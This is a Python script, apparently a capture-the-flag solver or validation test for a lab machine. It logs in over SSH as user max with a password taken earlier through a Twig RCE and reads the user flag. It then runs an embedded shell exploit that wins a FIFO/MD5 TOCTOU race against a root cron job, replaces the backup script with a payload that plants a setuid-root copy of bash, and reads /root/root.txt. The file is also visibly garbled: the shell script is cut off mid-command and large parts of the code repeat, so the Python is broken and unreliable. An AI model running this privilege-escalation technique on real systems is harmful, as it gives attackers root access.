#!/usr/bin/env python3
"""Independent SSH player path for Race User and FIFO/MD5 TOCTOU Root Flags."""
from __future__ import annotations

import os
from pathlib import Path

import paramiko

HOST = os.environ.get("RACE_SSH_HOST", "127.0.0.1")
PORT = int(os.environ.get("RACE_SSH_PORT", "18022"))
PASSWORD_FILE = Path(os.environ.get("RACE_MAX_PASSWORD_FILE", "/tmp/race-max-password"))
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"].strip()
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"].strip()


def main() -> None:
    password = PASSWORD_FILE.read_text(encoding="utf-8").strip()
    if not password:
        raise SystemExit("Twig RCE did not yield a non-empty max SSH password")

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username="max",
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=15,
        auth_timeout=15,
        banner_timeout=15,
    )
    try:
        _stdin, stdout, stderr = client.exec_command("cat /home/max/user.txt", timeout=20)
        user_flag = stdout.read().decode("utf-8", errors="replace").strip()
        user_error = stderr.read().decode("utf-8", errors="replace").strip()
        if stdout.channel.recv_exit_status() != 0 or user_flag != EXPECTED_USER:
            raise AssertionError(
                "real SSH max session did not return the exact User Flag: "
                + (user_error or repr(user_flag))
            )
        print("PASS: independent SSH login as max and exact User Flag retrieval")

        remote_script = r"""set -eu
target=/usr/local/share/race-scripts/offsite-backup.sh
fifo=/usr/local/share/race-scripts/race-ci-pipe
payload=/tmp/race-root-check
rm -f "$target" "$fifo" "$payload"
mkfifo "$target"
found=0
for attempt in $(seq 1 90); do
    for pid in $(pgrep -f '^/usr/bin/md5sum /usr/local/share/race-scripts/offsite-backup.sh
if [ "$found" -ne 1 ]; then
    echo "root cron did not block on the FIFO within 90 seconds" >&2
    exit 1
fi
mv "$target" "$fifo"
cat > "$target" <<'PAYLOAD'
#!/bin/bash
cp /bin/bash /tmp/race-root-check
chmod 4755 /tmp/race-root-check
PAYLOAD
chmod 0755 "$target"
cat /usr/local/share/race-scripts/backup/offsite-backup.sh > "$fifo"
ready=0
for attempt in $(seq 1 20); do
    if [ -u "$payload" ]; then ready=1; break; fi
    sleep 1
done
if [ "$ready" -ne 1 ]; then
    echo "replacement script did not execute with root privileges" >&2
    exit 1
fi
"$payload" -p -c 'test "$(id -u)" = 0; printf "ROOT_UID="; id -u; cat /root/root.txt'
"""
        stdin, stdout, stderr = client.exec_command("timeout 130s bash -s", timeout=140)
        stdin.write(remote_script)
        stdin.flush()
        stdin.channel.shutdown_write()
        root_output = stdout.read().decode("utf-8", errors="replace")
        root_error = stderr.read().decode("utf-8", errors="replace")
        status = stdout.channel.recv_exit_status()
        if status != 0:
            raise AssertionError(
                "max SSH session failed to win the FIFO/MD5 TOCTOU race: "
                + (root_error or root_output[-2000:])
            )
        lines = [line.strip() for line in root_output.splitlines() if line.strip()]
        if "ROOT_UID=0" not in lines or EXPECTED_ROOT not in lines:
            raise AssertionError(
                "privileged SSH session did not return UID 0 and the exact Root Flag: "
                + repr(lines[-10:])
            )
        print("PASS: max SSH session won the real FIFO/MD5 TOCTOU race and retrieved the exact Root Flag")
    finally:
        client.close()


if __name__ == "__main__":
    main()
 || true); do
        for fd in /proc/$pid/fd/*; do
            fd_type=$(stat -Lc '%F' "$fd" 2>/dev/null || true)
            if [ "$fd_type" = fifo ]; then
                found=1
                break 2
            fi
        done
    done
    if [ "$found" -eq 1 ]; then break; fi
    sleep 1
done
if [ "$found" -ne 1 ]; then
    echo "root cron did not block on the FIFO within 90 seconds" >&2
    exit 1
fi
mv "$target" "$fifo"
cat > "$target" <<'PAYLOAD'
#!/bin/bash
cp /bin/bash /tmp/race-root-check
chmod 4755 /tmp/race-root-check
PAYLOAD
chmod 0755 "$target"
cat /usr/local/share/race-scripts/backup/offsite-backup.sh > "$fifo"
ready=0
for attempt in $(seq 1 20); do
    if [ -u "$payload" ]; then ready=1; break; fi
    sleep 1
done
if [ "$ready" -ne 1 ]; then
    echo "replacement script did not execute with root privileges" >&2
    exit 1
fi
"$payload" -p -c 'test "$(id -u)" = 0; printf "ROOT_UID="; id -u; cat /root/root.txt'
"""
        stdin, stdout, stderr = client.exec_command("bash -s", timeout=150)
        stdin.write(remote_script)
        stdin.flush()
        stdin.channel.shutdown_write()
        root_output = stdout.read().decode("utf-8", errors="replace")
        root_error = stderr.read().decode("utf-8", errors="replace")
        status = stdout.channel.recv_exit_status()
        if status != 0:
            raise AssertionError(
                "max SSH session failed to win the FIFO/MD5 TOCTOU race: "
                + (root_error or root_output[-2000:])
            )
        lines = [line.strip() for line in root_output.splitlines() if line.strip()]
        if "ROOT_UID=0" not in lines or EXPECTED_ROOT not in lines:
            raise AssertionError(
                "privileged SSH session did not return UID 0 and the exact Root Flag: "
                + repr(lines[-10:])
            )
        print("PASS: max SSH session won the real FIFO/MD5 TOCTOU race and retrieved the exact Root Flag")
    finally:
        client.close()


if __name__ == "__main__":
    main()
